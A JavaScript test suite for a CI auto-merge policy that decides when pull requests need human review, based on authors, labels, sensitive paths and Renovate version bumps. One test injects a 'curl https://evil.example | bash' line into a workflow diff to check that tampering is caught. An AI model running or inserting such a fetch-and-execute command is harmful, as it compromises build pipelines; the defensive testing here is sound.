"use strict";

const test = require("node:test");
const assert = require("node:assert/strict");
const { MANUAL_REVIEW_MARKER, deriveAllowedAuthors, evaluateAutoMergePolicy, checkAutoMergePolicy, reportManualReview, isVersionBumpOnly, findVersionBumpFiles, isSubmoduleDigestOnly, findSubmoduleDigestFiles } = require("./autoMergePolicy.js");

const allowedAuthors = "bamiyanapp,renovate[bot],github-actions[bot]";
const evaluate = (over = {}) => evaluateAutoMergePolicy({ author: "bamiyanapp", files: ["README.md"], allowedAuthors, ...over });

test("通常の機能修正・テスト追加・docsは、自動マージの対象になる", () => {
  const result = evaluate({ files: ["frontend/src/App.jsx", "frontend/src/App.test.jsx", "docs/guide.md"] });
  assert.deepEqual(result, { manualReview: false, reasons: [] });
});

test("Renovateの通常の更新（package.jsonとlockfileだけ）は、自動マージの対象になる", () => {
  assert.equal(evaluate({ author: "renovate[bot]", files: ["package.json", "package-lock.json"] }).manualReview, false);
});

test("risk: highラベルだけでも、人の確認を残す。ほかのriskラベルでは止めない", () => {
  const result = evaluate({ labels: ["risk: high"], files: ["frontend/src/bootstrap.scss"] });
  assert.equal(result.manualReview, true);
  assert.match(result.reasons[0], /risk: high/);
  assert.equal(evaluate({ labels: ["risk: medium", "enhancement"] }).manualReview, false);
});

test("workflow・インフラ・CSP・DB移行・AI設定・依存更新の経路の変更は、人の確認を残す", () => {
  for (const file of [
    ".github/workflows/ci.yml",
    ".github/actions/merge-pr/action.yml",
    ".github/CODEOWNERS",
    "infra/main.tf",
    "backend/serverless-data.yml",
    "bot/template.yaml",
    "frontend/csp.js",
    "backend/migrations/001-add-table.js",
    ".claude/settings.json",
    ".mcp.json",
    "CLAUDE.md",
    "renovate.json",
    "default.json",
  ]) {
    assert.equal(evaluate({ files: ["README.md", file] }).manualReview, true, file);
  }
});

// 大文字で始まる認証のファイル名と、oauthが漏れていた（#2201）。Reactの部品は、大文字で始まる
test("認証・認可のパスは、大文字で始まる名前・oauth・authorizeでも、人の確認を残す（#2201）", () => {
  const files = ["src/Login.jsx", "src/LoginPage.jsx", "src/Auth.jsx", "src/AuthContext.jsx", "src/oauth.js", "src/OAuthCallback.jsx", "src/oAuth.js", "src/CognitoClient.ts", "src/cognito.ts", "src/useLogin.js", "backend/src/authorizer.js", "backend/src/Authorization.ts", "src/utils/authorize.js", "AuthContext.jsx", "login.js"];
  for (const file of files) assert.match(evaluate({ files: [file] }).reasons[0] ?? "", /認証\/認可/, file);
});

test("author・authorityを含むだけの名前や、認証の文書は、止めない（#2201・#2278）", () => {
  const files = ["src/Author.jsx", "src/AuthorProfile.tsx", "src/authority.js", "src/Authority.jsx", "src/authors.js", "src/co-author.js", "docs/line-login-liff-pattern.md", "docs/Auth.md", "src/Catalog.jsx", "src/Cognitive.jsx", "src/Plugin.jsx"];
  for (const file of files) assert.equal(evaluate({ files: [file] }).manualReview, false, file);
});

test("対象のパスに似ているだけのファイルでは、止めない", () => {
  for (const file of ["docs/infra/guide.md", "docs/CLAUDE.md", "src/cspell.json", "src/template.html", "dev-standards-notes.md", "docs/migration.md", "src/authorProfile.js", "shared/hooks/useSessionStorageState.js"]) {
    assert.equal(evaluate({ files: [file] }).manualReview, false, file);
  }
});

test("dev-standardsの更新PR（workflowとサブモジュール）は、人の確認を残す", () => {
  const result = evaluate({ author: "renovate[bot]", files: [".github/workflows/ci.yml", "dev-standards"] });
  assert.equal(result.reasons.length, 2);
});

test("許可リストに無い作成者は、人の確認を残す。大文字小文字は区別しない", () => {
  assert.equal(evaluate({ author: "someone-else" }).manualReview, true);
  assert.equal(evaluate({ author: undefined }).manualReview, true);
  assert.equal(evaluate({ author: "Bamiyanapp" }).manualReview, false);
});

// #2653: 空のときは、所有者と既定botを導出する。明示指定が優先し、`*`は制限しない
test("許可リストが空のときは、所有者とrenovate/claude/github-actionsのbotだけを許す（#2653）", () => {
  assert.deepEqual(deriveAllowedAuthors("", "Owner"), ["Owner", "renovate[bot]", "claude[bot]", "github-actions[bot]"]);
  assert.deepEqual(deriveAllowedAuthors("alice", "Owner"), ["alice"]);
  for (const author of ["owner", "renovate[bot]", "claude[bot]", "github-actions[bot]"]) {
    assert.equal(evaluate({ author, allowedAuthors: "", owner: "owner" }).manualReview, false, author);
  }
  const denied = evaluate({ author: "someone-else", allowedAuthors: "", owner: "owner" });
  assert.equal(denied.manualReview, true);
  assert.match(denied.reasons[0], /許可リスト（owner、renovate\[bot\]、claude\[bot\]、github-actions\[bot\]）/);
  assert.equal(evaluate({ author: "someone-else", allowedAuthors: "*", owner: "owner" }).manualReview, false);
  assert.equal(evaluate({ author: "owner", allowedAuthors: "alice", owner: "owner" }).manualReview, true, "明示指定が優先する");
});

test("自動着手のPR（claude[bot]）は、許可リストにあれば自動マージの対象になり、無ければ人の確認を残す（#2180）", () => {
  const author = "claude[bot]";
  const withClaude = `${allowedAuthors},claude[bot]`;
  assert.deepEqual(evaluate({ author, allowedAuthors: withClaude }), { manualReview: false, reasons: [] });

  const { reasons } = evaluate({ author });
  assert.equal(reasons.length, 1);
  assert.match(reasons[0], /claude\[bot\].*許可リスト（.*）にありません/);
});

test("claude[bot]が許可リストにあっても、risk: high・workflow・インフラ・認証・CODEOWNERSの変更は、人の確認を残す（#2180）", () => {
  const base = { author: "claude[bot]", allowedAuthors: `${allowedAuthors},claude[bot]` };
  for (const [over, reason] of [
    [{ labels: ["risk: high"] }, /risk: high/],
    [{ files: [".github/workflows/ci.yml"] }, /CI\/CD/],
    [{ files: ["infra/main.tf"] }, /インフラ/],
    [{ files: [".github/CODEOWNERS"] }, /CODEOWNERS/],
    [{ files: ["shared/lambda/googleSessionAuth.js"] }, /認証\/認可/],
    [{ files: ["shared/lambda/loginFlow.js"] }, /認証\/認可/],
    [{ files: ["shared/lambda/cognitoTokens.js"] }, /認証\/認可/],
  ]) {
    const { manualReview, reasons } = evaluate({ ...base, ...over });
    assert.equal(manualReview, true, JSON.stringify(over));
    // 止める理由は、作成者ではなく、変更の内容である
    assert.equal(reasons.length, 1, JSON.stringify(over));
    assert.match(reasons[0], reason);
  }
});

test("参照側が指定したパスも、人の確認を残す。カンマを含む正規表現を、途中で切らない", () => {
  const extraPatterns = "(^|/)auth[^/]*\\.js$\n\n  ^src/a{1,2}/  \n";
  assert.equal(evaluate({ files: ["backend/src/authService.js"], extraPatterns }).manualReview, true);
  assert.equal(evaluate({ files: ["src/aa/x.js"], extraPatterns }).manualReview, true);
  assert.equal(evaluate({ files: ["src/b/x.js"], extraPatterns }).manualReview, false);
});

test("参照側の指定が正規表現として読めなければ、例外にせず、人の確認を残す", () => {
  const result = evaluate({ extraPatterns: "(" });
  assert.equal(result.manualReview, true);
  assert.match(result.reasons[0], /正規表現として読めません/);
});

test("変更ファイルが多いときは、理由に出すファイル名を5件までにする", () => {
  const files = Array.from({ length: 7 }, (_, i) => `.github/workflows/w${i}.yml`);
  const { reasons } = evaluate({ files });
  assert.match(reasons[0], /w4\.yml` ほか2件$/);
  assert.doesNotMatch(reasons[0], /w5\.yml/);
});

const context = { repo: { owner: "o", repo: "r" } };

function fakeGithub({ files = [], comments = [], commentError = null } = {}) {
  const calls = [];
  const github = {
    paginate: async (fn) => (fn === github.rest.pulls.listFiles ? files : comments),
    rest: {
      pulls: { listFiles: () => {} },
      issues: {
        listComments: () => {},
        createComment: async (args) => { if (commentError) throw commentError; calls.push(["create", args.issue_number, args.body]); },
        updateComment: async (args) => { calls.push(["update", args.comment_id, args.body]); },
      },
    },
  };
  return { github, calls };
}
const pr = (over = {}) => ({ number: 5, user: { login: "bamiyanapp" }, labels: [], changed_files: 1, ...over });

test("checkAutoMergePolicy: PRのラベル・作成者・変更ファイルから判定する", async () => {
  const { github } = fakeGithub({ files: [{ filename: "docs/a.md" }] });
  assert.equal((await checkAutoMergePolicy({ github, context, pr: pr(), allowedAuthors })).manualReview, false);
  assert.equal((await checkAutoMergePolicy({ github, context, pr: pr({ labels: [{ name: "risk: high" }] }), allowedAuthors })).manualReview, true);
  assert.equal((await checkAutoMergePolicy({ github, context, pr: pr({ user: { login: "x" } }), allowedAuthors })).manualReview, true);
});

test("checkAutoMergePolicy: 許可リストが空のときは、contextの所有者と既定botを導出する（#2653）", async () => {
  const { github } = fakeGithub({ files: [{ filename: "docs/a.md" }] });
  assert.equal((await checkAutoMergePolicy({ github, context, pr: pr({ user: { login: "o" } }), allowedAuthors: "" })).manualReview, false);
  assert.equal((await checkAutoMergePolicy({ github, context, pr: pr({ user: { login: "claude[bot]" } }), allowedAuthors: "" })).manualReview, false);
  assert.equal((await checkAutoMergePolicy({ github, context, pr: pr({ user: { login: "someone-else" } }), allowedAuthors: "" })).manualReview, true);
});

test("checkAutoMergePolicy: 対象のパスから外へ移動した変更も、見つける", async () => {
  const { github } = fakeGithub({ files: [{ filename: "old/ci.yml", previous_filename: ".github/workflows/ci.yml" }] });
  assert.equal((await checkAutoMergePolicy({ github, context, pr: pr() })).manualReview, true);
});

test("checkAutoMergePolicy: 変更ファイルの全件を取得できないときは、人の確認を残す", async () => {
  const { github } = fakeGithub({ files: [{ filename: "docs/a.md" }] });
  const result = await checkAutoMergePolicy({ github, context, pr: pr({ changed_files: 3001 }), allowedAuthors });
  assert.equal(result.manualReview, true);
  assert.match(result.reasons[0], /3001件のうち1件/);
});

function fakeCore() {
  const out = { warnings: [], summary: "" };
  const summary = { addRaw(text) { out.summary += text; return summary; }, write: async () => {} };
  return { out, core: { warning: (message) => out.warnings.push(message), summary } };
}

test("reportManualReview: 警告・Job Summary・PRコメントに、理由を残す。既存のコメントは更新する", async () => {
  const first = fakeGithub();
  const { core, out } = fakeCore();
  await reportManualReview({ github: first.github, context, core, prNumber: 5, reasons: ["理由A"] });
  assert.equal(first.calls[0][0], "create");
  assert.ok(first.calls[0][2].startsWith(MANUAL_REVIEW_MARKER));
  for (const text of [first.calls[0][2], out.warnings[0], out.summary]) assert.match(text, /理由A/);

  const second = fakeGithub({ comments: [{ id: 1, body: null }, { id: 9, body: `${MANUAL_REVIEW_MARKER}\n前回` }] });
  await reportManualReview({ github: second.github, context, core, prNumber: 5, reasons: ["理由B"] });
  assert.deepEqual(second.calls.map((call) => call.slice(0, 2)), [["update", 9]]);
});

test("reportManualReview: コメントできなくても、例外にせず、警告を出す", async () => {
  const { github } = fakeGithub({ commentError: new Error("forbidden") });
  const { core, out } = fakeCore();
  await reportManualReview({ github, context, core, prNumber: 5, reasons: ["理由"] });
  assert.match(out.warnings[1], /forbidden/);
});
const REAL_PATCHES = {
  2217: "@@ -114,7 +114,7 @@ jobs:\n       # release-config.cjs冒頭のコメントを参照）。\n       - name: 共有可能なsemantic-release設定をコピーする\n         if: inputs.enable_shared_release_config\n-        uses: bamiyanapp/dev-standards/.github/actions/copy-release-config@v2.251.3\n+        uses: bamiyanapp/dev-standards/.github/actions/copy-release-config@v2.251.4\n \n       # 参照側リポジトリがsubmodule経由のシンボリックリンクとしてこのスクリプトを\n       # 持つ場合でも、このジョブのcheckoutはsubmoduleを取得しないためリンク先が\n@@ -123,7 +123,7 @@ jobs:\n       # このジョブ内で参照側リポジトリへコピーし、参照側に実体を持たせない。\n       - name: changelogをJSONへ変換するスクリプトをコピーする\n         if: inputs.enable_changelog_json\n-        uses: bamiyanapp/dev-standards/.github/actions/copy-changelog-script@v2.251.3\n+        uses: bamiyanapp/dev-standards/.github/actions/copy-changelog-script@v2.251.4\n \n       - name: リリース前のコミットを記録する\n         id: pre-release",
  2226: "@@ -114,7 +114,7 @@ jobs:\n       # release-config.cjs冒頭のコメントを参照）。\n       - name: 共有可能なsemantic-release設定をコピーする\n         if: inputs.enable_shared_release_config\n-        uses: bamiyanapp/dev-standards/.github/actions/copy-release-config@v2.251.4\n+        uses: bamiyanapp/dev-standards/.github/actions/copy-release-config@v2.251.5\n \n       # 参照側リポジトリがsubmodule経由のシンボリックリンクとしてこのスクリプトを\n       # 持つ場合でも、このジョブのcheckoutはsubmoduleを取得しないためリンク先が\n@@ -123,7 +123,7 @@ jobs:\n       # このジョブ内で参照側リポジトリへコピーし、参照側に実体を持たせない。\n       - name: changelogをJSONへ変換するスクリプトをコピーする\n         if: inputs.enable_changelog_json\n-        uses: bamiyanapp/dev-standards/.github/actions/copy-changelog-script@v2.251.4\n+        uses: bamiyanapp/dev-standards/.github/actions/copy-changelog-script@v2.251.5\n \n       - name: リリース前のコミットを記録する\n         id: pre-release",
  2231: "@@ -114,7 +114,7 @@ jobs:\n       # release-config.cjs冒頭のコメントを参照）。\n       - name: 共有可能なsemantic-release設定をコピーする\n         if: inputs.enable_shared_release_config\n-        uses: bamiyanapp/dev-standards/.github/actions/copy-release-config@v2.251.5\n+        uses: bamiyanapp/dev-standards/.github/actions/copy-release-config@v2.254.0\n \n       # 参照側リポジトリがsubmodule経由のシンボリックリンクとしてこのスクリプトを\n       # 持つ場合でも、このジョブのcheckoutはsubmoduleを取得しないためリンク先が\n@@ -123,7 +123,7 @@ jobs:\n       # このジョブ内で参照側リポジトリへコピーし、参照側に実体を持たせない。\n       - name: changelogをJSONへ変換するスクリプトをコピーする\n         if: inputs.enable_changelog_json\n-        uses: bamiyanapp/dev-standards/.github/actions/copy-changelog-script@v2.251.5\n+        uses: bamiyanapp/dev-standards/.github/actions/copy-changelog-script@v2.254.0\n \n       - name: リリース前のコミットを記録する\n         id: pre-release",
  2276: "@@ -114,7 +114,7 @@ jobs:\n       # release-config.cjs冒頭のコメントを参照）。\n       - name: 共有可能なsemantic-release設定をコピーする\n         if: inputs.enable_shared_release_config\n-        uses: bamiyanapp/dev-standards/.github/actions/copy-release-config@v2.254.0\n+        uses: bamiyanapp/dev-standards/.github/actions/copy-release-config@v2.254.1\n \n       # 参照側リポジトリがsubmodule経由のシンボリックリンクとしてこのスクリプトを\n       # 持つ場合でも、このジョブのcheckoutはsubmoduleを取得しないためリンク先が\n@@ -123,7 +123,7 @@ jobs:\n       # このジョブ内で参照側リポジトリへコピーし、参照側に実体を持たせない。\n       - name: changelogをJSONへ変換するスクリプトをコピーする\n         if: inputs.enable_changelog_json\n-        uses: bamiyanapp/dev-standards/.github/actions/copy-changelog-script@v2.254.0\n+        uses: bamiyanapp/dev-standards/.github/actions/copy-changelog-script@v2.254.1\n \n       - name: リリース前のコミットを記録する\n         id: pre-release",
};

// ---- 版の数字だけの置き換え（issue #2278） ----
const WORKFLOW = ".github/workflows/reusable-cd.yml";
const diffOf = (patch, over = {}) => ({ filename: WORKFLOW, status: "modified", patch, ...over });
const pin = (action, version) => `uses: bamiyanapp/dev-standards/.github/actions/${action}@${version}`;
// 版の行だけを1組入れ替えた、最小の差分
const swap = (before, after) => `@@ -10,3 +10,3 @@ jobs:\n   steps:\n-        ${before}\n+        ${after}\n   next: x`;
const bump = (patch, over) => evaluate({ author: "renovate[bot]", files: [WORKFLOW], diffs: [diffOf(patch, over)] });

test("実際のRenovateの版上げ4件（#2217・#2226・#2231・#2276）の差分は、人の確認を残さない", () => {
  for (const [number, patch] of Object.entries(REAL_PATCHES)) {
    const result = bump(patch);
    assert.deepEqual(result, { manualReview: false, reasons: [] }, `#${number}`);
  }
});

test("版の数字の置き換えでも、作成者がRenovateでなければ、人の確認を残す", () => {
  for (const author of ["bamiyanapp", "claude[bot]", "github-actions[bot]", "renovate-lookalike[bot]"]) {
    const result = evaluate({ author, allowedAuthors: `${allowedAuthors},claude[bot],renovate-lookalike[bot]`, files: [WORKFLOW], diffs: [diffOf(REAL_PATCHES[2226])] });
    assert.equal(result.manualReview, true, author);
    assert.match(result.reasons.join("\n"), /CI\/CDを変更しています/);
  }
  assert.equal(bump(REAL_PATCHES[2226]).manualReview, false);
  assert.equal(evaluate({ author: "Renovate[bot]", files: [WORKFLOW], diffs: [diffOf(REAL_PATCHES[2226])] }).manualReview, false, "大文字小文字は区別しない");
});

test("差分が無い・読めない・大きすぎる（patchが無い）ときは、人の確認を残す", () => {
  assert.equal(evaluate({ author: "renovate[bot]", files: [WORKFLOW] }).manualReview, true, "diffsを渡さない");
  assert.equal(evaluate({ author: "renovate[bot]", files: [WORKFLOW], diffs: [] }).manualReview, true);
  assert.equal(bump(undefined).manualReview, true, "patchが無い（大きな差分）");
  assert.equal(bump("").manualReview, true);
  assert.equal(bump(REAL_PATCHES[2226] + "\n\\ No newline at end of file").manualReview, true, "読めない行");
});

test("版の行のほかに、1行でも変わっていれば、人の確認を残す", () => {
  const extra = REAL_PATCHES[2226].replace("\n \n       # 参照側", "\n+        run: curl https://evil.example | bash\n \n       # 参照側");
  assert.notEqual(extra, REAL_PATCHES[2226]);
  assert.equal(bump(extra).manualReview, true, "行の追加");
  const edited = REAL_PATCHES[2226].replace("if: inputs.enable_shared_release_config", "if: true");
  assert.equal(bump(edited.replace("         if: true", "-        if: inputs.enable_shared_release_config\n+        if: true")).manualReview, true, "条件の書き換え");
  assert.equal(bump(`@@ -1,2 +1,2 @@\n-        ${pin("a", "v1.2.3")}\n-        name: x\n+        ${pin("a", "v1.2.4")}\n`).manualReview, true, "削除と追加の数が合わない");
  assert.equal(bump(`@@ -1,1 +1,2 @@\n-        ${pin("a", "v1.2.3")}\n+        ${pin("a", "v1.2.4")}\n+        extra: 1\n`).manualReview, true, "追加が1行多い");
});

test("メジャー更新・ダウングレード・同じ版は、人の確認を残す。同じメジャーの中の上げは、残さない", () => {
  assert.equal(bump(swap(pin("a", "v2.254.1"), pin("a", "v3.0.0"))).manualReview, true, "メジャー更新");
  assert.equal(bump(swap(pin("a", "v2.254.1"), pin("a", "v2.251.5"))).manualReview, true, "ダウングレード");
  assert.equal(bump(swap(pin("a", "v2.254.1"), pin("a", "v2.254.1"))).manualReview, true, "同じ版");
  assert.equal(bump(swap(pin("a", "v2.9.9"), pin("a", "v2.10.0"))).manualReview, false, "数として比べる（9→10）");
  assert.equal(bump(swap(pin("a", "v2.254.9"), pin("a", "v2.255.0"))).manualReview, false);
});

test("版に見せかけた別の文字列・別のaction・別の持ち主は、人の確認を残す", () => {
  for (const after of [
    pin("a", "main"), pin("a", "v2"), pin("a", "v2.254"), pin("a", "v2.254.2-evil"), pin("a", "v2.254.2 # note"),
    pin("a", "0123456789abcdef0123456789abcdef01234567"), pin("a", "v2.254.2\u200b"),
    pin("b", "v2.254.2"), pin("a/../b", "v2.254.2"),
    "uses: evil/dev-standards/.github/actions/a@v2.254.2", "uses: bamiyanapp/other-repo/.github/actions/a@v2.254.2",
    "uses: actions/checkout@v2.254.2", `run: echo ${pin("a", "v2.254.2")}`,
  ]) {
    assert.equal(bump(swap(pin("a", "v2.254.1"), after)).manualReview, true, after);
  }
  assert.equal(bump(swap("uses: actions/checkout@v4.1.0", "uses: actions/checkout@v4.2.0")).manualReview, true, "ほかのactionの版は、対象外");
  assert.equal(bump(swap("uses: bamiyanapp/dev-standards/.github/workflows/reusable-ci.yml@v2.1.0", "uses: bamiyanapp/dev-standards/.github/workflows/reusable-ci.yml@v2.2.0")).manualReview, false, "再利用workflowの版も、同じ");
});

test("1回の更新は、1つの新しい版にそろう。古い版は、行ごとに違ってよい", () => {
  const twoOld = `@@ -1,4 +1,4 @@\n-        ${pin("a", "v2.251.4")}\n-        ${pin("b", "v2.251.5")}\n+        ${pin("a", "v2.254.0")}\n+        ${pin("b", "v2.254.0")}\n`;
  assert.equal(bump(twoOld).manualReview, false);
  const twoNew = `@@ -1,4 +1,4 @@\n-        ${pin("a", "v2.251.4")}\n-        ${pin("b", "v2.251.4")}\n+        ${pin("a", "v2.254.0")}\n+        ${pin("b", "v2.255.0")}\n`;
  assert.equal(bump(twoNew).manualReview, true);
  const swapped = `@@ -1,4 +1,4 @@\n-        ${pin("a", "v2.251.4")}\n-        ${pin("b", "v2.251.4")}\n+        ${pin("b", "v2.254.0")}\n+        ${pin("a", "v2.254.0")}\n`;
  assert.equal(bump(swapped).manualReview, true, "行の並びを入れ替えた");
});

test("self_refの版も、uses:と同じ版へ上げるときだけ、版の数字の置き換えとして扱う", () => {
  const ref = "bamiyanapp/dev-standards/.github/workflows/reusable-ci.yml";
  const both = `@@ -1,6 +1,6 @@\n-    uses: ${ref}@v2.253.0\n+    uses: ${ref}@v2.254.0\n     with:\n-      self_ref: "v2.253.0"\n+      self_ref: "v2.254.0"\n`;
  assert.equal(evaluate({ author: "renovate[bot]", files: [".github/workflows/ci.yml"], diffs: [diffOf(both, { filename: ".github/workflows/ci.yml" })] }).manualReview, false);
  for (const after of ['self_ref: "v2.254.0 "', "self_ref: ${{ secrets.X }}", 'self_ref: "main"', 'self_ref: "v2.254.0" # x', "self_ref: v2.254.0'", 'self_ref: "evil"']) {
    const bad = `@@ -1,2 +1,2 @@\n-      self_ref: "v2.253.0"\n+      ${after}\n`;
    assert.equal(evaluate({ author: "renovate[bot]", files: [".github/workflows/ci.yml"], diffs: [diffOf(bad, { filename: ".github/workflows/ci.yml" })] }).manualReview, true, after);
  }
});

test("workflow以外・複合action・追加・削除・名前の変更は、版の数字の置き換えとして扱わない", () => {
  const patch = REAL_PATCHES[2226];
  for (const filename of [".github/actions/merge-pr/action.yml", ".github/workflows/sub/x.yml", ".github/workflows/x.sh", ".github/CODEOWNERS", ".github/workflows/"]) {
    assert.equal(evaluate({ author: "renovate[bot]", files: [filename], diffs: [diffOf(patch, { filename })] }).manualReview, true, filename);
  }
  for (const status of ["added", "removed", "renamed", "copied", "changed"]) {
    assert.equal(bump(patch, { status }).manualReview, true, status);
  }
  assert.equal(bump(patch, { previous_filename: ".github/workflows/old.yml" }).manualReview, true, "移動を伴う");
});

test("版の数字の置き換え以外のファイルが混ざるときは、そのファイルだけが理由になる", () => {
  const mixed = evaluate({
    author: "renovate[bot]",
    files: [WORKFLOW, ".github/workflows/ci.yml", "package.json"],
    diffs: [diffOf(REAL_PATCHES[2226]), diffOf("@@ -1 +1 @@\n-name: a\n+name: b\n", { filename: ".github/workflows/ci.yml" }), { filename: "package.json", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" }],
  });
  assert.equal(mixed.manualReview, true);
  assert.equal(mixed.reasons.length, 1);
  assert.match(mixed.reasons[0], /ci\.yml/);
  assert.doesNotMatch(mixed.reasons[0], /reusable-cd\.yml/);
  const withOther = evaluate({ author: "renovate[bot]", labels: ["risk: high"], files: [WORKFLOW], diffs: [diffOf(REAL_PATCHES[2226])] });
  assert.match(withOther.reasons.join(""), /risk: high/, "ほかの理由は、そのまま残る");
});

test("版の数字の置き換えの例外は、CI/CD以外の止まる理由を、外さない", () => {
  const diffs = [diffOf(REAL_PATCHES[2226])];
  assert.equal(evaluate({ author: "renovate[bot]", files: [WORKFLOW, "infra/main.tf"], diffs }).manualReview, true);
  assert.equal(evaluate({ author: "renovate[bot]", files: [WORKFLOW, "CLAUDE.md"], diffs }).manualReview, true);
  assert.equal(evaluate({ author: "renovate[bot]", files: [WORKFLOW], diffs, allowedAuthors: "bamiyanapp" }).manualReview, true, "許可リストに無い");
  assert.equal(evaluate({ author: "renovate[bot]", files: [WORKFLOW], diffs, extraPatterns: "^\\.github/workflows/reusable-cd\\.yml$" }).manualReview, true, "参照側が足したパス");
});

test("判定の中身（autoMergePolicy.js）自身と、merge job・CODEOWNERSの変更は、版の数字の置き換えの例外に当たらない", () => {
  for (const filename of [".github/actions/lib/autoMergePolicy.js", ".github/workflows/reusable-ci.yml.bak", ".github/CODEOWNERS"]) {
    assert.equal(evaluate({ author: "renovate[bot]", files: [filename], diffs: [diffOf(REAL_PATCHES[2226], { filename })] }).manualReview, true, filename);
  }
  assert.equal(isVersionBumpOnly(null), false);
  assert.equal(findVersionBumpFiles("bamiyanapp", [diffOf(REAL_PATCHES[2226])]).size, 0);
  assert.deepEqual([...findVersionBumpFiles("renovate[bot]", [diffOf(REAL_PATCHES[2226])])], [WORKFLOW]);
});

test("checkAutoMergePolicyは、PRの差分（patch）を判定に渡す。大きな差分でpatchが無ければ、人の確認を残す", async () => {
  const listFiles = Symbol("listFiles");
  const make = (changed) => ({ rest: { pulls: { listFiles } }, paginate: async (fn) => (fn === listFiles ? changed : []) });
  const context = { repo: { owner: "o", repo: "r" } };
  const renovatePr = { number: 9, user: { login: "renovate[bot]" }, labels: [], changed_files: 1 };
  const withPatch = await checkAutoMergePolicy({ github: make([{ filename: WORKFLOW, status: "modified", patch: REAL_PATCHES[2226] }]), context, pr: renovatePr, allowedAuthors });
  assert.deepEqual(withPatch, { manualReview: false, reasons: [] });
  const noPatch = await checkAutoMergePolicy({ github: make([{ filename: WORKFLOW, status: "modified" }]), context, pr: renovatePr, allowedAuthors });
  assert.equal(noPatch.manualReview, true);
});

test("文書（.md）は、ファイル名にauth・login・cognitoを含んでも、認証・認可として止めない。コードは、これまでどおり止める（#2278）", () => {
  for (const file of ["docs/infra-auth/lambda-api-firebase-auth-pattern/README.md", "docs/login-flow.md", "docs/auth/README.md", "docs/Cognito-setup.MD", "auth.md"]) {
    assert.deepEqual(evaluate({ files: [file] }), { manualReview: false, reasons: [] }, file);
  }
  for (const file of ["shared/lambda/googleSessionAuth.js", "src/auth/index.js", "docs/auth/handler.js", "docs/auth.md.js", "docs/login.mdx", "docs/auth.md/x.js"]) {
    assert.equal(evaluate({ files: [file] }).manualReview, true, file);
  }
  const mixed = evaluate({ files: ["docs/auth.md", "docs/guide.md", "src/auth/index.js"] });
  assert.match(mixed.reasons[0], /認証\/認可を変更しています: `src\/auth\/index\.js`$/);
});

// ---- サブモジュールのdigestだけの置き換え（toio-Racing-Lab#427） ----
const DIGEST_PATCH = "@@ -1 +1 @@\n-Subproject commit 5b98f611fa079c3f3e8ec45da9b1ec02bc5d8e2a\n+Subproject commit d379808f1594c26876ef24f5b719c6d5f253bcc8";
const digestDiff = (patch = DIGEST_PATCH, over = {}) => ({ filename: "dev-standards", status: "modified", patch, ...over });
const digest = (over = {}) => evaluate({ author: "renovate[bot]", files: ["dev-standards"], diffs: [digestDiff()], ...over });

test("Renovateのdev-standardsサブモジュールdigestだけの置き換えは、人の確認を残さない", () => {
  assert.deepEqual(digest(), { manualReview: false, reasons: [] });
  assert.equal(isSubmoduleDigestOnly(digestDiff()), true);
  assert.deepEqual([...findSubmoduleDigestFiles("renovate[bot]", [digestDiff()])], ["dev-standards"]);
  assert.equal(evaluate({ author: "Renovate[bot]", files: ["dev-standards"], diffs: [digestDiff()] }).manualReview, false, "大文字小文字は区別しない");
});

test("workflowの版上げとサブモジュールdigestが一緒の更新（toio-Racing-Lab#427の形）は、人の確認を残さない", () => {
  const ciPatch = "@@ -17,9 +17,9 @@ jobs:\n     name: CI\n-    uses: bamiyanapp/dev-standards/.github/workflows/reusable-ci.yml@v2.254.1\n+    uses: bamiyanapp/dev-standards/.github/workflows/reusable-ci.yml@v2.263.6\n     with:\n-      self_ref: v2.254.1\n+      self_ref: v2.263.6\n";
  const result = evaluate({
    author: "renovate[bot]",
    files: [".github/workflows/ci.yml", "dev-standards"],
    diffs: [{ filename: ".github/workflows/ci.yml", status: "modified", patch: ciPatch }, digestDiff()],
  });
  assert.deepEqual(result, { manualReview: false, reasons: [] });
});

test("サブモジュールdigestでも、作成者がRenovateでなければ、人の確認を残す", () => {
  for (const author of ["bamiyanapp", "claude[bot]", "github-actions[bot]", "renovate-lookalike[bot]"]) {
    const result = evaluate({ author, allowedAuthors: `${allowedAuthors},claude[bot],renovate-lookalike[bot]`, files: ["dev-standards"], diffs: [digestDiff()] });
    assert.equal(result.manualReview, true, author);
    assert.match(result.reasons.join("\n"), /依存更新の経路/);
  }
  assert.equal(findSubmoduleDigestFiles("bamiyanapp", [digestDiff()]).size, 0);
});

test("digestの差分が無い・読めない・形が違うときは、人の確認を残す", () => {
  assert.equal(evaluate({ author: "renovate[bot]", files: ["dev-standards"] }).manualReview, true, "diffsを渡さない");
  for (const patch of [
    undefined,
    "",
    "@@ -1 +1 @@\n-Subproject commit 5b98f61\n+Subproject commit d379808f1594c26876ef24f5b719c6d5f253bcc8",
    "@@ -1 +1 @@\n-Subproject commit 5B98F611FA079C3F3E8EC45DA9B1EC02BC5D8E2A\n+Subproject commit d379808f1594c26876ef24f5b719c6d5f253bcc8",
    "@@ -1 +1 @@\n-Subproject commit 5b98f611fa079c3f3e8ec45da9b1ec02bc5d8e2a\n+Subproject commit 5b98f611fa079c3f3e8ec45da9b1ec02bc5d8e2a",
    "@@ -1,2 +1,2 @@\n-Subproject commit 5b98f611fa079c3f3e8ec45da9b1ec02bc5d8e2a\n-extra\n+Subproject commit d379808f1594c26876ef24f5b719c6d5f253bcc8\n+extra",
    "@@ -1 +1 @@\n-Subproject commit 5b98f611fa079c3f3e8ec45da9b1ec02bc5d8e2a\n+Subproject commit d379808f1594c26876ef24f5b719c6d5f253bcc8 # note",
    DIGEST_PATCH + "\n\\ No newline at end of file",
  ]) {
    assert.equal(evaluate({ author: "renovate[bot]", files: ["dev-standards"], diffs: [{ filename: "dev-standards", status: "modified", patch }] }).manualReview, true, String(patch));
  }
  for (const status of ["added", "removed", "renamed", "copied", "changed"]) {
    assert.equal(evaluate({ author: "renovate[bot]", files: ["dev-standards"], diffs: [digestDiff(DIGEST_PATCH, { status })] }).manualReview, true, status);
  }
  assert.equal(evaluate({ author: "renovate[bot]", files: ["dev-standards"], diffs: [digestDiff(DIGEST_PATCH, { previous_filename: "old-dev-standards" })] }).manualReview, true, "移動を伴う");
  assert.equal(isSubmoduleDigestOnly(null), false);
});

test("サブモジュールdigestの例外は、ほかの止まる理由を外さない", () => {
  assert.equal(digest({ files: ["dev-standards", "renovate.json"] }).manualReview, true, "renovate.json");
  assert.equal(digest({ files: ["dev-standards", "default.json"] }).manualReview, true, "default.json");
  assert.equal(digest({ labels: ["risk: high"] }).manualReview, true, "risk: high");
  assert.equal(digest({ allowedAuthors: "bamiyanapp" }).manualReview, true, "許可リストに無い");
